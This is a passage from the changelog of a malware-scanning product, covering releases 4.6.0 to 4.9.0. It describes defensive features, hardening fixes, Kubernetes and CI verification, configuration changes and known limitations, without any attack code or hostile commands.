  it after about 15 minutes, before any step ran ("The job was not acquired by
  Runner", on 2026-11-23, 2026-12-01 and twice on 2026-12-07). The new workflow
  `rerun-unstarted` re-runs the failed jobs of a `tests`, `quality`, `docker` or
  `desktop-platforms` run when every failed job is of that kind, until the
  run's third attempt; a failure that ran on a runner is left for a person, and
  the release is never re-run from it.

## [4.9.0] — 2026-12-07

Fixes from the 2026-11-30 audit and its follow-up, the B4 fuzzing validation,
the Kubernetes deployment run on clusters, and desktop checks on Linux, Windows
and macOS runners. Detection weights, thresholds, YARA rules and the result
schema (1.4) are unchanged. Evidence: `docs/VERIFICATION_MATRIX.md` sections
24 to 38; finding IDs: `docs/FINDINGS_REGISTER.md`.

### Changed

- New workflow `desktop-platforms`: the GUI smoke test and a tour of every page
  on Linux, Windows and macOS runners; the real-process containment, folder
  lock, worker-limit and helper tests with new tests for a suspended writer and
  a real `icacls` lock; Controlled Folder Access set and restored on Windows;
  and the packaged Windows GUI started, captured and checked for missing
  layers. All passed (verification matrix section 37). The tour also runs at
  125 and 150 % and fails on a cut-off label; with real-time protection on,
  Controlled Folder Access refused an unknown program's write and allowed it
  once turned off (section 38).
- Kubernetes: the `k8s-verify` workflow also runs the manual checks at the base
  resources: shutdown during a scan, the content update with a test-signed pack
  (a pack signed by an unlisted key is refused) and certificate rotation (intel
  leaf, intel CA, an untrusted CA, the API certificate), then
  `verify-cluster.sh` again. Every check passed with Calico and Cilium,
  local-path and a CSI driver (verification matrix section 36).
- Kubernetes: `verify-cluster.sh` passed every check with the base resources
  (analysis 6 GiB) on two-node kind clusters on GitHub-hosted runners, with
  Calico 3.33 and Cilium 1.20, each with local-path and with the
  `csi-driver-host-path` CSI driver, which applies `fsGroup`; two concurrent
  45 MB scans peaked at 640 MiB (verification matrix section 35). New manual
  workflow `k8s-verify`. The render command in the Kubernetes guide used an
  absolute path that kustomize 5 refuses; it now uses a relative one.
- Kubernetes: `verify-cluster.sh` also passed every check with Calico 3.33 as the
  network plugin, on two nodes (verification matrix section 34).
- Kubernetes `verify-cluster.sh`: the restart test now scales intel to zero and
  back instead of deleting its Pod (a deleted Pod was replaced inside the
  client's time-out, so the outage could go unseen), and restores it on exit if
  the run stops; it needs permission to scale the Deployment. The listener's
  positive control is retried up to five times and a miss is INCONCLUSIVE, no
  longer FAIL. Second kind run on two nodes, with the content update, shutdown
  during a scan, two concurrent scans and certificate rotation: every check
  passed (verification matrix section 33).
- Kubernetes: `deploy/kubernetes/verify-cluster.sh` ran for the first time, on a
  local kind cluster with intel and every changing test, and every check passed
  (verification matrix section 32). The docs now show how to read the image ID
  of a `kind load`ed image from the node, and note that `local-path` storage
  ignores `fsGroup`.
- macOS installer packages (D11): each decompressed Scripts or Payload stream
  now counts against the archive byte budget once, readable or not, so a
  package whose entries share one compressed range cannot decompress past the
  budget. A large package can reach the budget slightly earlier (cpio headers
  now count) and then reads partial.
- VirusTotal pacing (E4) is shared by the scan workers of one install through a
  small `virustotal.pace` file next to the result cache, so a new worker no
  longer starts with a fresh quota and a free key stays at 4 requests a minute.
- On Linux, `WORKER_MEMORY_MB` from 1 to 1023 is now refused at startup (WM-1):
  under that limit no scan worker could start, so every file failed closed
  unscanned. To upgrade, use 0 (no limit) or 1024 or more; the default stays
  2048. macOS and Windows are unchanged.
- `AEGIS_API_AUTH_WINDOW_SECONDS` and `AEGIS_API_AUTH_LOCKOUT_SECONDS` must be
  above 0: 0 silently switched the failed-token lockout off (never a documented
  setting), and the API now refuses to start with it (AR-2). To upgrade, remove
  either line from `.env` or the environment (defaults 300 and 900 seconds) or
  set a positive number.
- CI: the GitHub Actions moved to their Node 24 releases, still pinned by commit:
  checkout 7.0.1, setup-python 7.1.0, download-artifact 8.0.2,
  action-gh-release 3.0.3 and gh-action-sigstore-python 3.5.0 (replaces
  Dependabot PRs #23 to #27). download-artifact 8 now fails a release on an
  artifact digest mismatch instead of warning.
- Fuzzing (B4 attribution): both Atheris harnesses now print the selected target
  and every thread's Python stack when memory passes `AEGIS_FUZZ_TRACE_MB`
  (default 3072, below the 4096 MB stop; 0 turns it off; Linux only), so an
  out-of-memory stop names the code that allocated. `parser-fuzz` keeps finding
  inputs (`oom-*`, `crash-*`, `timeout-*`) for 90 days instead of 14.

### Fixed

- GUI label fit: at 125 and 150 % display scaling, wrapped descriptions were
  wider than their panels and cut off; the Dashboard's heuristic-layer status
  was cut in a 1024-wide window, and long folder paths were cut. Wrapped text
  now follows the width it gets (verification matrix section 38).
- Packaged Windows GUI: the macro layer was off in `hrd-scanner-gui.exe`
  because oletools flushes the console streams at import on Windows and a
  windowed program has none. The import now gets stand-in streams; the console
  build was not affected (verification matrix section 37).
- Worker memory limit and helper programs (PR-M1): on Windows the Job Object
  now also sets a total job limit, so the worker and the helpers it starts
  share one limit; on macOS the watchdog adds the memory of the worker's
  tracked helpers. Linux is unchanged (each helper keeps its own RLIMIT_AS;
  containers add their memory limit).
- Bounded memory for hostile OLE streams and per-page PDF decoding (B4-O1,
  B4-P1). Validated 2026-12-02 on GitHub-hosted runners: they remove the
  reproduced fuzzing out-of-memory stops, and 27.5 / B4 is closed (the original
  2026-10-29 inputs expired, so their exact cause is not confirmed).
- CAPE reports are read within 128 MiB; a larger one is a sandbox error
  (PR-S2). Quarantine restore never overwrites a file that appears meanwhile
  (PR-Q1); a restarted folder monitor never revives its stopped loop (PR-F1).
- API: `.env` upload limits honoured (AR-1); a long upload name keeps its
  right-to-left override and extension for the name checks (AR-3).
- Partial answers are no longer taken as clean or cached: an LLM reply without
  a verdict (RV-L1), an LLM answer on partly read text (RV-L2), a VirusTotal
  record with no engine results (RV-V1).
- Alert outbox: non-UTF-8 entries removed, a deleted `sent/` folder recreated
  (RV-O1, RV-O2). Canary checks run on their own thread (RV-C1).
- Audit 2026-11-30 ([findings](docs/tasks/audit-2026-11-30.md)): e-mail alerts
  for a file name cut on a space; one VirusTotal pace for lookups and uploads in
  the intel service; every X-Forwarded-For line read; unreadable folders logged;
  nested report text made printable; overlapping scan folders scan a file once;
  `--allow` on a file without a final newline; canary alert files never
  overwritten; embedded Outlook items within the attachment budget; faster
  `.msg` cap and hidden-column checks; absurd Office key-derivation costs skipped.
- Audit follow-up 2026-12-02: the folder monitor scans files whose names start
  with `hrd_` or `aegis_`; a malformed rule-pack key is skipped, not fatal; large
  signed programs keep their signature; installer, notebook, script and archive
  content that is not inspected is reported, so such scans read partial or
  locked; a plain `.jse` is emulated as written.

### Upgrade notes

- Linux: `WORKER_MEMORY_MB` from 1 to 1023 is refused at startup when scan
  isolation is on. Use 0 (no limit) or 1024 or more; the default stays 2048.
- API: `AEGIS_API_AUTH_WINDOW_SECONDS` and `AEGIS_API_AUTH_LOCKOUT_SECONDS`
  must be above 0, or the API refuses to start. Remove the line (defaults 300
  and 900 seconds) or set a positive number.
- Installer, notebook, script and archive content that is not inspected is now
  reported, so some scans that read complete in 4.8.0 read partial or locked.
- VirusTotal pacing writes a small `virustotal.pace` file next to the result
  cache. Schema 1.4 is unchanged.

### Known limitations

- Legal review of `docs/THIRD_PARTY.md` is still open (`docs/RELEASE_READINESS.md`).
- Kubernetes ran on kind clusters only (locally and on GitHub-hosted runners),
  not on a managed cluster.
- No real-sample or real-service validation: the detection rate on real
  malware is not measured, and the 4.6.0 false-alarm figure was not re-measured.
- Desktop binaries are unsigned (Authenticode / notarisation need certificates, X2).
- The canary `network_off` action was not run for real on the desktop runners.

## [4.8.0] — 2026-11-25

Desktop monitoring, alerting and cloud reporting, plus the production-hardening
review (`review/production-hardening`, PR #47). Finding IDs and evidence:
`docs/FINDINGS_REGISTER.md` and `docs/VERIFICATION_MATRIX.md`. Published first
as the pre-release 4.8.0-rc1.

### Added

- Desktop folder monitoring with settling, deduplication, bounded queues,
  own-output exclusion, isolated scans and quarantine/restore integration.
- Persistent webhook and e-mail alert outbox, retry and expiry; canary alerts;
  verified TLS SMTP with hourly/daily caps. Docker uses one fixed-metadata intel
  operation; desktop sends directly.
- Optional desktop S3-compatible upload of redacted reports and structured log
  events, local spool/retries/expiry and explicit full-detail opt-in.
- GUI Monitoring and Alerts & cloud pages, delivery status and tests, quarantine
  key export/import, and isolation failure/retry feedback.

- Optional Kubernetes deployment (`deploy/kubernetes/`, `docs/KUBERNETES.md`):
  one analysis Pod with the TLS proxy, a default-deny NetworkPolicy, restricted
  Pod Security, an isolation gate (init container and readiness probe), read-only
  detection content updated by a Job, a manifest checker and operator scripts.
  An optional intel component (`components/intel`) runs the external services in
  their own Pod; analysis reaches it over TLS on one port (`AEGIS_INTEL_URL`,
  `AEGIS_INTEL_CA_FILE`, `AEGIS_INTEL_SERVER_NAME`: a private CA and the
  certificate's name are verified), its only network path.
  **Limitations:** not run on a cluster yet; one replica, no high availability;
  with intel, analysis has that authenticated path rather than Docker's
  `network_mode: none`; isolation depends on the cluster enforcing NetworkPolicy;
  `/tmp` is not `noexec`. Docker Compose remains the reference deployment.
- Scan-failed and incomplete-scan notices; findings reported before a worker
  failed are kept in its result.
- Complete-scan rates and family-label coverage in the evaluation tools; a manual
  tool to refresh the hash-pinned lock files.

### Changed

- Schema 1.4 adds `provenance.isolation`; result fields remain compatible.
- Every scan uses isolated workers by default, including single files. Worker
  dispatch waits for ready messages; API readiness reflects live startup failures.
- Scheduled jobs survive individual failures; raising scans report failure.
- Python 3.12 CI installs the shipped lock on all three OSes; Python 3.9 uses
  latest compatible dependencies as the recorded S-04 exception. API and
  Hypothesis extras are required. Release publication requires successful checks.

- More scans are reported as `partial` when part of a file was not inspected
  (cut streams, unread CHM pages, oversized XML or relationship parts, IMAP size
  limits, unusable LLM replies, a web page's payloads at the nesting limit, payloads
  beyond a page's five-payload limit, a page cut at its 20 MB read limit). Web
  results gain an additive `skipped` list; the schema version is unchanged.
- Workers reply with bounded, checked JSON instead of pickle; an upload is read
  only after its token is checked.
- The API and intel refuse non-finite or negative numeric limits at start-up, and
  the API refuses to start when `AEGIS_API_TOKEN_FILE` is set but unreadable or
  empty (it used to fall back to `AEGIS_API_TOKEN`).
- The bundled proxy's body limit is 51 MiB (was 52 MB, below the API's 50 MiB
  file limit).
- An upload must arrive within `AEGIS_API_UPLOAD_SECONDS` (600 s by default), or
  the API answers 408 and frees the scan slot.
- Alert retries carry stable identifiers: a webhook `Idempotency-Key` header and
  an e-mail `Message-ID` derived from the alert id. Delivery is at least once.
- With e-mail switched off on the intel service, e-mail alerts are no longer
  queued, and e-mail already queued is removed with a warning.
- The Kubernetes isolation gate probes the network only when the manifests ask
  for it (`AEGIS_GATE_LIVE`, `AEGIS_GATE_TARGETS`); run elsewhere it refuses.
- CI: the bandit gate also scans `deploy/`; the dependency audit runs daily; the
  Linux test jobs fail when the Kubernetes render tests are skipped for a missing
  `kubectl`.
- `deploy/kubernetes/verify-cluster.sh` needs `--image-digest` (the build under
  test) and stops when a container runs another image; with intel deployed it
  checks a wrong certificate name, the secrets in the intel Pod and an intel
  restart, counts a blocked connection only after its positive control, and
  exits 3 when a result is inconclusive. Its restart test deletes a Pod only when
  the Pod belongs to a Deployment labelled `aegis-sentinel.io/verification=disposable`
  (on the Deployment and its Pod template), not merely to a labelled namespace.
- Replies from the intel service are read with a 1 MiB limit (both the Docker
  socket and the Kubernetes HTTPS transport) and in the identity encoding only.
  An oversized, compressed or cut-short reply, or a successful reply that is not
  JSON (it used to read as an empty answer), is now an error of that layer.

### Fixed

- A worker that kept sending progress messages ran past the scan time limit and
  memory watchdog; a worker that failed to start left its temporary folder; a
  worker's result naming another file is refused (auto-quarantine acted on that
  path).
- Alert outbox: a malformed entry, a failed rewrite or a temporary read error no
  longer blocks or deletes other alerts; an alert that cannot be queued no longer
  drops the rest of its batch; a delivered channel whose record failed is not
  sent again.
- Linear-time pattern checks for web, script, mail and embedded content; bounded
  CHM, OCR and declared-size handling; special files no longer hang a scan.
- Sandbox, VirusTotal and LLM waits are bounded by the worker's remaining time,
  and the static result is kept when they stall.
- Helper programs are stopped with their worker; on Windows, "access denied" is
  no longer read as a dead process.
- False-positive fixes for quoted commands, ransom-report prose, shadow-copy
  listings and administrative commands; a right-to-left override in a top-level
  file name is flagged.
- Many smaller reliability fixes in the CLI, GUI delivery, IMAP, rule packs,
  backups and deployment scripts (see the register).
- The Kubernetes manifest checker accepted an intel egress range that covers a
  private range without being a default route (for example `0.0.0.0/1` plus
  `128.0.0.0/1`), which let intel reach cluster addresses.
- Visible text that a text limit leaves unread now makes the scan partial with a
  reason (TX-1): web pages and SVG over 2 MiB, PDF text over 200,000 characters
  or 50 pages, Word and other Office text over 200,000 characters, OCR pages
  after 20 or after a time-limit stop, and e-mail bodies over 200,000
  characters (`scan_results.text_extraction.not_checked`,
  `mail.body_not_checked`). Text ending exactly at a limit is not partial. The
  limits, the text inspected, scores and verdicts are unchanged.
- The printable-strings pass (TX-2) now reports its limits the same way: strings
  past its 200,000-character output, or in the bytes after its 32 MiB read, make
  the scan partial (`scan_results.text_extraction.strings_not_checked`). Any file
  with more than 200,000 characters of printable strings, common for programs
  and PDFs of a few MB, now scans as partial; strings, scores and verdicts are
  unchanged. The search after the 32 MiB read is bounded to 32 MiB more (TX-2b):
  bytes after the first 64 MiB are reported as not inspected for strings
  (partial), and strings that cannot reach the output are no longer kept in
  memory (TX-R2).
- A web page or SVG that ends at the 2 MiB text limit followed only by white
  space or markup (a final newline, closing tags, a script) no longer reads as
  partial (TX-R1); only visible text after the limit counts.

### Security

- Rule-pack versions and rollback versions are validated and install paths
  confined; active metadata replacement is atomic.
- DMG and CHM members are streamed from 7-Zip through extraction budgets.
- Quarantine refuses files changed since scanning. Dependency locks carry hashes
  and release/image installs require them.
- No detection weights, thresholds or inspection coverage changed.

### Upgrade notes

- Create `deploy/secrets/smtp_password` before starting the new Compose file
  (empty when mail is off). SMTP settings and credentials belong to intel.
- Isolation startup failure returns API 503 and CLI exit 3; affected files are
  unscanned. `ISOLATE_SCANS=0` is development only and refused in production.
- Rule-pack versions must be numeric dotted components. Schema 1.4 is additive.
- Cloud is off by default and desktop only. Configure the bucket's 90-day
  lifecycle and restricted upload identity separately; local spool defaults to
  30 days/1 GiB. Uploads are not tamper-evident. See `docs/OPERATIONS.md`.
- Development validation and outstanding production prerequisites are recorded
  in `docs/PROJECT_REVIEW.md`.

### Known limitations

- Legal review is still open (`docs/RELEASE_READINESS.md`, remaining blocker 2).
- The Kubernetes deployment has not been run on a cluster.
- No real-sample or real-service validation was done for this release.
- Desktop binaries are unsigned (Authenticode / notarisation need certificates, X2).
- Parser fuzzing in CI (27.5 / B4) runs only on manual dispatch.

## [4.7.0] — 2026-10-28

The on-prem production edition (`docs/RELEASE_SCOPE.md`). First published as the pre-release 4.7.0-rc1 the same day; 4.7.0 has the same changes with the final version number.

### Added

- **Per-layer capabilities** (`engine/capabilities.py`): every pipeline layer reports `up`, `down` (with what it needs) or `disabled` (with the setting), from the engines the scanner really built. The start-up log lists every layer this way, plus the external services (`llm`, `virustotal`, `sandbox`) and whether each is on. This also fixes the v4.6.0 binaries' start-up log, which did not show the PE layer (`pe:on`).
- **`GET /ready`**, distinct from `/health` (process alive): 200 only when the YARA rules compiled, the indicator registry loaded with every category cap, the report / data / temporary folders accept a file, isolated workers start (a warm-up scan at start-up), and, in the production profile, every required layer is up. Otherwise 503. With the bearer token it lists each check and every layer's state; without it, only `{"ready": ...}`. The API logs ready / not ready at start-up.
- **`AEGIS_PROFILE`** (`standard` or `production`, validated at start-up).
- **Scan completeness** (`engine/completeness.py`, result schema **1.2**, additive): every result has
  - `scan_status`: `complete`, `partial` (an applicable, enabled layer errored, was unavailable or was skipped, or content was not unpacked), `locked` (encrypted content not opened: archive members, password-protected Office files and, newly detected, PDFs that need a user password), `unsupported` (a format with no type-specific analysis), or `failed` (worker timeout, crash or memory limit);
  - `incomplete_reasons`: one `{member_path, layer, reason, status}` per gap;
  - `verdict_label`, e.g. `Clean (partial scan)`.

  A container takes its most severe member status: failed > locked > partial > unsupported > complete. Intended skips (score already 100, allowlisted file, a layer that does not apply to the file type, an optional layer switched off) do not make a scan partial. The status never changes the score, the verdict or the response action: a malicious member keeps its full score next to a locked one.
- **Provenance** in every result (`provenance`, schema 1.2) and in the text report's header (`engine/provenance.py`):
  - engine, schema and registry versions (with `+override`);
  - the YARA rules (bundled / rule pack / custom folder, version, SHA-256 over the compiled files) and the fuzzy-signature database (source, SHA-256);
  - the profile and the external services (`llm`, `virustotal`, `sandbox`: off, or how each is used);
  - the layers disabled or down for this installation, with the reason;
  - for each file, the layers that ran, were unavailable, did not apply, failed or were skipped (with the reason).

  It never contains a key, token, password or service URL. `GET /version` also returns the rules, the profile and the external services.
- A clean score on an incomplete scan never shows as plain "Clean": text reports have a "Scan completeness" line and a "NOT FULLY INSPECTED" section, flagged files list their gaps, the GUI shows the label in the results table and the detail window, and webhooks / JSON Lines carry `scan_status`.
- **Production profile configuration** (`AEGIS_PROFILE=production`): switching off a required layer (`QR_SCAN_ENABLED=0`, `ML_ENABLED=0`), a missing `YARA_RULES_DIR` or `EMULATION_ENABLED=1` stops the program at start-up.
- **GUI:** the result view lists every gap of an incomplete scan (layer, reason, member) and the provenance (rules version and hash, registry, schema, profile, external services, layers that did not run). Settings has a **Diagnostics** section: required layers that are down, configuration warnings, switched-off layers, with Re-check and a copyable report. On first launch the app reports, once, any required layer that cannot run on this computer.
- **Undo a quarantine from the result view:** after "Quarantine file" an Undo button restores the file to its folder, after a confirmation. It never overwrites a file that took the name meanwhile, and each restore is audit-logged.
- **Desktop alerts on Windows** (toast notifications through the built-in WinRT API); before, a canary tripwire raised no notification there.
- **What left the machine, per file** (`provenance.shared`, result schema **1.3**, additive): one entry per external service a scan really contacted. VirusTotal records `sha256`, plus `file` when it uploaded; the LLM records `text` and whether it was `local` or `cloud`; the sandbox records `file`. Archive and mail members are included with their path, and an answer from a cache records nothing. The text report has a "Sent outside" line, the GUI shows it per file, and each share is logged (`external_share`, no content).
- **Delay-loaded imports** are read by the PE layer (data directory 13, RVA form): an injection chain bound on first use no longer escapes the import checks, even in a program with no ordinary import table. Results list `delay_loaded_dlls`.
- **Evaluation you can trust** (`tools/evaluate.py`, `tools/calibrate_weights.py`, `tools/splits.py`):
  - files are hashed first; duplicates count once, and files labelled both malicious and benign are left out;
  - a fixed, family-grouped calibration / test split (`--split`), and cross-validation folds grouped by family, so a family is never on both sides;
  - a worst-case detection rate that counts errors and timeouts as misses;
  - a scan-completeness table, and `split` and `scan_status` columns in `results.csv`;
  - files whose content is a format the engine analyses (PE, ELF, LNK, OneNote, CHM, MSI) are measured even when the extension is not on the list, so MalwareBazaar's `<sha256>.elf` / `.lnk` samples count.
- **Operations:** `deploy/backup.sh` and `deploy/restore.sh` for the Docker deployment, and the docs `docs/OPERATIONS.md` (install to uninstall), `docs/RUNBOOKS.md`, `docs/DATA_POLICY.md`, `docs/SUPPORT.md` and `docs/THIRD_PARTY.md` (for legal review).
- `--capabilities [cli|gui|api]` prints the layer states as JSON. With a build flavour, it exits 1 when a layer that flavour requires is not up.
- **Docker deployment** (`Dockerfile`, `docker-compose.yml`, `deploy/`): three services from a pinned image.
  - `analysis` runs `aegis-api` with `network_mode: none` (no interface but loopback) and listens on a Unix socket; it holds no external-service secret, and the detection content is mounted read-only.
  - `intel` (`aegis-intel`, `api/intel.py`) is the only service with egress. It offers fixed operations only: VirusTotal hash look-up, upload when `VT_UPLOAD_UNKNOWN` is on, LLM analysis, and sandbox submit and poll of its own tasks. Inputs are validated exactly, the shared `AEGIS_INTEL_TOKEN` is required, each operation is rate-limited, and each external service has a session that refuses every origin outside the configuration, redirects included.
  - `proxy` (Caddy) terminates TLS with the operator's certificate.
  - Every service runs non-root with a read-only root file system, all capabilities dropped, no-new-privileges, Docker's default seccomp profile, memory / CPU / process limits and a size-limited `noexec` tmpfs. Secrets are Docker secrets.
  - `deploy/check-deployment.sh` (run in CI by `docker.yml`) proves the isolation from inside the running containers and scans a file through TLS.
- `AEGIS_INTEL_SOCKET` / `AEGIS_INTEL_TOKEN`: the scanner reaches VirusTotal, the LLM and the sandbox through the intel service; capability states show `... via intel`, or `down` when it is unreachable.
- **Faster API uploads with the same isolation:** `AEGIS_API_SPARE_WORKERS` (default one per scan slot) workers are started ahead and each scans exactly one upload. Small-file latency with uploads 2 s apart: p50 1,399 ms to 257 ms (measured on macOS).
- `AEGIS_API_SOCKET` (serve on a Unix socket), `AEGIS_API_TOKEN_FILE`, `CACHE_DB_PATH`, and `python -m api.probe SOCKET [PATH]` (container health check).

### Fixed / security

- **API authentication throttling.** The rate-limit buckets were keyed on IP address + token, so a client rotating wrong tokens got a fresh bucket for every guess. Now:
  - a per-IP limit applies before authentication (`AEGIS_API_IP_RATE_PER_MINUTE`, `AEGIS_API_IP_BURST`);
  - an address that is locked out is refused before the token is compared;
  - each failed constant-time compare is recorded against the address, and `AEGIS_API_AUTH_FAILURES` failures within `AEGIS_API_AUTH_WINDOW_SECONDS` lock it out for `AEGIS_API_AUTH_LOCKOUT_SECONDS` (429 with Retry-After);
  - a valid token keeps its per-client quota.

  `GET /ready` shows its details only to a valid token, through the same policy, so it cannot be used to guess tokens. Lockouts are logged (`auth_lockout`) and counted in `/metrics` (`auth_failed`, `auth_locked`).

- **Secrets out of `.env`** (`engine/secret_store.py`). The desktop app used to write API keys in plain text into `.env`; it now saves them to the OS keyring (macOS Keychain, Windows Credential Manager, Linux Secret Service), reads each one back to verify it, and writes nothing to disk when no keyring is available.
  - Precedence: the process environment, or `NAME_FILE` (Docker secrets), then the keyring, then `.env`.
  - First-run migration: secrets in `.env` are written to the keyring and read back. Only when every value matches are their lines removed (atomic rewrite, permissions kept); on any failure `.env` is left untouched and a warning names the secret, never its value.
  - The start-up log shows each secret's source. New dependency: `keyring` (pure Python; added to the lock with its dependencies).

- **Stale answers after a content or configuration change.** Verdicts were never cached, but cached evidence and loaded content could be stale:
  - LLM answers are now keyed by the prompt version and the engine version as well as the back-end and model;
  - VirusTotal answers are keyed by the upload setting, so turning `VT_UPLOAD_UNKNOWN` on is no longer ignored for 6 hours;
  - sandbox reports are keyed by the CAPE server and options;
  - a running scanner reloads the YARA rules, the active rule pack, the fuzzy signatures and the allowlist when they change on disk, before the next top-level scan.

- **Cache poisoning from a scan worker.** In the Docker deployment the scan workers, which open hostile files, read and wrote the result cache. One exploited parser could plant a clean VirusTotal, LLM or sandbox answer for another file. With `AEGIS_INTEL_SOCKET` the analysis side now keeps no cache of external answers. The intel service caches them in its own volume, and only from the real service's reply, keyed by what it derives itself: the requested hash, the hash of the bytes it received, the hash of the text it was given. Without intel (desktop, CLI) the local cache is unchanged.
- **The macOS memory watchdog missed compressed memory.** It read resident size, so a worker filling memory with repetitive data used gigabytes without being stopped. It now reads the physical footprint, which includes compressed memory. The memory-limit test allocated an untouched buffer that macOS never made resident, so it tested nothing there (B5); it now writes the memory it allocates.
- **Temp folders of a crashed scanner stayed behind** (outside Docker): worker folders carry the scanner's process id, and the next scanner removes those of processes that no longer exist.
- **`--resume-pid` acted on any process** and resume / unlock left no log entry. The tripwire now records which processes it suspended, with their program names. `--resume-pid PID|all` resumes only those, refuses a reused pid, and audit-logs each resume and unlock with the OS user.
- **No implicit cloud LLM in the production profile.** `LLM_PROVIDER=auto` falls back to OpenAI whenever the local Ollama is unreachable, so a passing outage could send documents to the cloud. The production profile now requires `none`, `ollama` or `openai`, and the server image defaults to `none`. The intel service now validates its own settings at start.
- **Documents a parser could not read were reported as complete scans.** A damaged PDF or Office file gave empty text that looked like "no text". YARA errors (including its timeout), macro-analysis errors and relationship-scan errors appeared only in a free-text detail. Each now makes the scan `partial` with the parser's error, and these layers' results carry an `error` field. A program merely named `.pdf` is analysed as what it is and stays complete.
- **Containers that could not be opened were reported as complete scans.** A damaged or truncated ZIP, an archive the extractor could not open, and a mail over the analysis size limit (or one that failed to parse) all came back "Clean, complete" with nothing inside inspected. Each is now `partial` with its reason. Scores and verdicts are unchanged.
- **Encrypted RAR with only bsdtar** (as on a stock Mac) said "needs a RAR decompressor" although one was installed. It now says bsdtar cannot decrypt and names 7-Zip, unrar or unar; the archive layer's state and the GUI diagnostics show the same note (B1).
- **Rule packs: no replay of older content, signed rollback, compromise recovery.** `--allow-downgrade` installed any older signed pack, including one whose rules are known to be bypassed. Older packs, or the same pack again, are now always refused. A rollback is a signed pack with a newer version that carries `rollback_of` (`tools/rulepack.py rollback`). Each install records its signing key. Removing a compromised key from `RULEPACK_PUBLIC_KEYS` stops the scanner from using what that key signed, and a pack signed by a new key installs even if the attacker published a huge version (`docs/RULE_PACKS.md`).
- **The log file grew without limit.** It now rotates at `LOG_MAX_MB` (20), keeping `LOG_BACKUPS` (5) old files. Expired cache answers, which were never served, are now deleted when the cache opens.
- `--capabilities` printed log lines to stdout before its JSON; its output is now only the JSON.
- The quarantine and restore audit lines now name the OS user.
- **X-Forwarded-For spoofing behind an appending proxy.** With `AEGIS_API_TRUST_PROXY=1` the first entry was used, which a proxy that appends (nginx `$proxy_add_x_forwarded_for`) takes from the client. Each request could claim a new address and escape the per-address rate limit and the token lockout. The last entry, which the trusted proxy added, is used now.
- **A killed worker's unpacked files stayed in the temp folder.** A worker stopped for the timeout or the memory limit cannot clean up, so repeated hostile files could fill a size-limited `/tmp`. Each worker now has its own temporary folder, which the parent removes.
- **Scanning loaded the containment code.** Validation imported `core.response` on every start. It is now imported only when `CANARY_RESPONSE` is set. The production profile refuses `CANARY_RESPONSE` (containment is desktop-only), and the server image does not contain it.
- **The engine did not start without the optional OCR packages** (`pytesseract`, `pdf2image` were imported unconditionally). OCR is now skipped when they are missing.
- The readiness storage check required the data folder to be writable, which ruled out read-only detection content. It now checks where scans write: reports, the cache, and temporary files.

- The start-up "Detection layers" line did not list `pe:on` (cosmetic; the layer ran; PR #21).

### Release and CI

- Releases include the server images (`aegis-sentinel-server-<version>-linux-amd64.tar.gz`, for `docker load` on an offline host), built and proven by the deployment check first.
- An SBOM per artifact, from the environment it was built in (the image also lists its Debian packages), instead of one SBOM of the lock file; every file is checksummed and Sigstore-signed.
- Every GitHub Action is pinned to a commit SHA, and Dependabot proposes updates. A tag can be moved; a SHA cannot. This matters most in the release job, which can publish and sign.
- mypy in CI runs against every optional package (`requirements.lock`); the 10 errors that only a full install showed are fixed.
- `docs/RELEASING.md`: tagging, what a release contains, verifying signatures, offline install, and the Authenticode / notarisation steps once certificates exist.

### Changed

- The sandbox client has `submit()` and `poll()` steps (`analyze()` uses them), and the LLM back-ends accept an injected HTTP session.
- LLM back-ends mark real failures (API error, unreachable server) with an `error` field, so they count as a partial scan rather than as "nothing to analyse".
- A file over `fuzzy_max_bytes` is recorded in `layer_skips` (the fuzzy layer did not run on it).
- **Builds fail on a missing required dependency** (`build.py`): every package a production-profile layer needs, and the GUI toolkit, must be installed (preflight). The smoke test runs `--capabilities cli` on the packaged program and fails the build, and so the release job, when a required layer is not up in the artifact. A folder build must contain customtkinter. Host tools a desktop binary cannot bundle (a RAR decompressor, the zbar library) are reported, not required; the Docker image must carry them.

## [4.6.0] — 2026-10-26

### Added

- **Windows PE layer** (`detectors/pe_analysis.py`, standard library only):
  - per-section entropy, packer section names and writable+executable sections;
  - the import table parsed by name, with three combinations checked: the process-injection chain, encryption + directory walking + file writing in unsigned programs, and imports resolved only at run time;
  - shadow-copy and backup deletion command lines (T1490) in ASCII and UTF-16. The tools' own help text does not match;
  - the overlay without the Authenticode certificate (a program appended to a program, near-random data that is no known installer);
  - malformed headers;
  - whether a signature directory is present (not verified).

  Nine technical indicators (registry `2026.10.23-1`), a `[PE]` report line and a GUI section. Folder scans now include `.exe`, `.dll`, `.scr`, `.cpl` and `.sys`.
- **Canary containment** (`core/containment.py`, new `CANARY_RESPONSE` actions):
  - `stop_writers` suspends (or, with `CANARY_CONTAIN_MODE=terminate`, kills) the processes that have files open for writing in the canary folders, together with their child processes. Linux uses `/proc` fd + fdinfo, macOS `lsof`, Windows the Restart Manager.
  - Never touched: this tool and its ancestors, system, indexing and antivirus processes, Restart Manager "critical" processes, and other users' processes.
  - `lock_folders` removes write access: `chmod a-w` with the original modes saved on POSIX, a deny ACE for Everyone via icacls on Windows.
  - `controlled_folder_access` turns on Defender's Controlled Folder Access.
  - Actions always run containment first.
  - `--resume-pid` and `--unlock-folders` undo the containment.
  - The real-time watcher passes the paths it saw change.
- **Memory limits on Windows and macOS** for scan workers: a Job Object with `JOB_OBJECT_LIMIT_PROCESS_MEMORY` on Windows, and a parent-side resident-memory watchdog (libproc `proc_pidinfo`) on macOS.
- **Start-up configuration validation** (`engine/validation.py`): ranges, allowed values, URLs, canary actions, IMAP and LLM prerequisites, conflicting settings. Unparseable numbers and booleans in the environment are errors instead of silent defaults. The CLI exits with code 2, the GUI shows a dialog, the API refuses to start.
- **Structured logs** (`LOG_FORMAT=json`, `LOG_LEVEL`) with the events `scan_started`, `scan_completed` (sha256, verdict, risk score, duration), `layer_error` and `scan_batch` (files/s).
- **Runtime metrics** (`engine/metrics.py`): files, bytes, files/s, average scan time, verdict counts, errors per layer, time-outs and crashes, rejected API requests. Exposed as `GET /metrics` (JSON, or `?format=prometheus`). Results carry `scan_duration_ms` (schema 1.1, additive).
- **REST API abuse limits** (`api/limits.py`):
  - upload size enforced before the multipart body is parsed (413);
  - per-client token buckets: 429 with Retry-After;
  - a cap on concurrent scans: 503;
  - `AEGIS_API_TRUST_PROXY` for X-Forwarded-For behind a reverse proxy.
- `docs/DEPLOYMENT.md`: nginx and Caddy TLS configurations, systemd hardening, log shipping and Prometheus scraping.

### Changed

- **Typed signals** (`detectors/signals.py`): one dataclass per layer replaces the untyped signals dict. Layer `run()` methods are annotated, so mypy checks writers and readers. The dict shape is still accepted, and a misspelt field raises.
